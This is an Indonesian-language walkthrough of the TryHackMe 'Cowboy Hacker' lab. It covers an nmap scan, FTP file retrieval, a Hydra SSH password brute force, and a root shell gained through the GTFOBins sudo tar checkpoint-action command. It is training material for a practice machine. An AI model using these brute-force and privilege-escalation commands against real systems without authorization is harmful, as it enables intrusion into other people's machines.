# TryHackMe — Cowboy Hacker

**Platform:** TryHackMe  
**Room:** [Cowboy Hacker](https://tryhackme.com/room/cowboyhacker)  
**Difficulty:** Easy  
**Category:** Enumeration, FTP, SSH, Brute Force, Linux Privilege Escalation

---

## 1. Introduction

Pada room ini, objective utamanya adalah mendapatkan akses ke mesin target, menemukan user flag, kemudian melakukan privilege escalation untuk memperoleh root access.

Beberapa teknik yang akan digunakan:

- Port scanning menggunakan Nmap.
- FTP enumeration.
- Password brute force menggunakan Hydra.
- SSH authentication.
- Linux privilege escalation melalui konfigurasi sudo.
- Exploitation menggunakan GTFOBins.

## 2. Initial Enumeration

Sebelum melakukan eksploitasi, langkah pertama adalah mengidentifikasi service yang berjalan pada target.

Set target IP sebagai environment variable:

```bash
export IP=10.10.81.11
```

Kemudian jalankan full port scan menggunakan Nmap:

```bash
nmap -sC -sV -A -T4 -v -p- -oN scans/nmap.initial $IP
```

### Nmap Parameters

| Parameter | Fungsi |
|---|---|
| `-sC` | Menjalankan default NSE scripts. |
| `-sV` | Mengidentifikasi versi service. |
| `-A` | Mengaktifkan aggressive scan. |
| `-T4` | Menggunakan timing template lebih cepat. |
| `-v` | Menampilkan informasi tambahan selama scanning. |
| `-p-` | Memindai seluruh TCP ports. |
| `-oN` | Menyimpan output dalam format normal. |

### Open Ports

Hasil scanning menunjukkan tiga port yang dapat diakses:

| Port | Service | Keterangan |
|---|---|---|
| 21 | FTP | File Transfer Protocol |
| 22 | SSH | Secure Shell |
| 80 | HTTP | Web Server |

Dari hasil tersebut, FTP menjadi service pertama yang perlu diperiksa karena berpotensi menyediakan informasi tambahan mengenai sistem target.

## 3. FTP Enumeration

Hubungkan ke FTP server:

```bash
ftp $IP
```

Setelah berhasil masuk, periksa file yang tersedia.

Terdapat dua file menarik:

- `task.txt`
- `locks.txt`

Download kedua file untuk dianalisis lebih lanjut:

```bash
get task.txt
get locks.txt
```

Isi `task.txt` memberikan petunjuk mengenai username yang digunakan pada sistem target.

Sementara itu, `locks.txt` berisi kumpulan kandidat password yang dapat digunakan dalam pengujian autentikasi.

**Finding:**

- Username: `lin`
- Password candidates: `locks.txt`

## 4. SSH Password Brute Force

Selanjutnya, gunakan Hydra untuk menguji kombinasi username dan password terhadap SSH service.

```bash
hydra -l lin -P locks.txt ssh://$IP
```

Penjelasan parameter:

| Parameter | Fungsi |
|---|---|
| `-l` | Menentukan satu username. |
| `-P` | Menggunakan file berisi password candidates. |
| `ssh://` | Menentukan target menggunakan SSH. |

Perlu diperhatikan bahwa `-P` menggunakan huruf kapital untuk membaca password list, sedangkan `-p` digunakan untuk satu password tertentu.

Hydra berhasil menemukan kredensial yang valid:

```text
Username: lin
Password: Red*EDIT*at3
```

Dengan kredensial tersebut, kita sudah bisa melanjutkan ke tahap SSH authentication.

## 5. Initial Access — SSH

Login ke mesin target:

```bash
ssh lin@$IP
```

Setelah berhasil terhubung, periksa direktori kerja saat ini:

```bash
pwd
ls -la
```

File user flag ternyata dapat ditemukan langsung melalui direktori yang tersedia.

User flag:

```text
THM{CR*EDIT*T3}
```

Simpan flag tersebut sebagai bukti bahwa initial access berhasil diperoleh.

## 6. Privilege Escalation Enumeration

Berikutnya, tujuan kita adalah mendapatkan hak akses root.

Langkah awal adalah memeriksa konfigurasi sudo milik user saat ini:

```bash
sudo -l
```

Hasil pemeriksaan menunjukkan bahwa user `lin` mempunyai izin menjalankan binary `tar` menggunakan sudo.

Ini merupakan konfigurasi yang menarik karena beberapa binary Linux dapat disalahgunakan untuk memperoleh shell dengan privilege yang lebih tinggi apabila hak akses sudo dikonfigurasi secara tidak aman.

## 7. Exploitation — GTFOBins

Untuk memvalidasi potensi penyalahgunaan binary `tar`, kita dapat menggunakan referensi GTFOBins.

Reference:

https://gtfobins.github.io/gtfobins/tar/

GTFOBins merupakan database yang mendokumentasikan bagaimana Unix binaries dapat dimanfaatkan dalam konteks privilege escalation dan restricted environments.

Berdasarkan teknik yang tersedia, `tar` dapat digunakan untuk menjalankan perintah melalui checkpoint action.

Jalankan:

```bash
sudo /bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

Kemudian validasi privilege yang diperoleh:

```bash
id
```

Jika berhasil, output akan menunjukkan bahwa shell berjalan dengan UID 0.

Artinya, privilege escalation berhasil dan kita sekarang mempunyai akses root.

## 8. Root Flag

Setelah memperoleh root access, periksa direktori root:

```bash
cd /root
ls -la
```

Temukan dan baca file root flag:

```bash
cat /root/root.txt
```

Root flag:

```text
THM{80*EDIT*3r}
```

---

## 9. Conclusion

Room Cowboy Hacker memperkenalkan beberapa konsep fundamental dalam Linux penetration testing.

Beberapa hal yang bisa dipelajari dari challenge ini:

1. **Enumeration:** Mengidentifikasi port dan service yang berjalan menggunakan Nmap.
2. **FTP Enumeration:** Mengumpulkan informasi dari file yang tersedia pada FTP server.
3. **Credential Attacks:** Menggunakan Hydra untuk menguji password candidates pada SSH.
4. **Initial Access:** Menggunakan kredensial valid untuk memperoleh akses melalui SSH.
5. **Privilege Escalation:** Mengidentifikasi konfigurasi sudo yang berpotensi tidak aman.
6. **GTFOBins:** Memanfaatkan binary `tar` untuk mendapatkan root shell.

**Key Takeaway:**

Jangan langsung berasumsi bahwa privilege escalation membutuhkan exploit kernel atau vulnerability yang kompleks. Kesalahan konfigurasi permission pada binary yang diizinkan melalui sudo saja dapat membuka jalan menuju root access.

**Room Status:** Completed  
**User Access:** Obtained  
**Root Access:** Obtained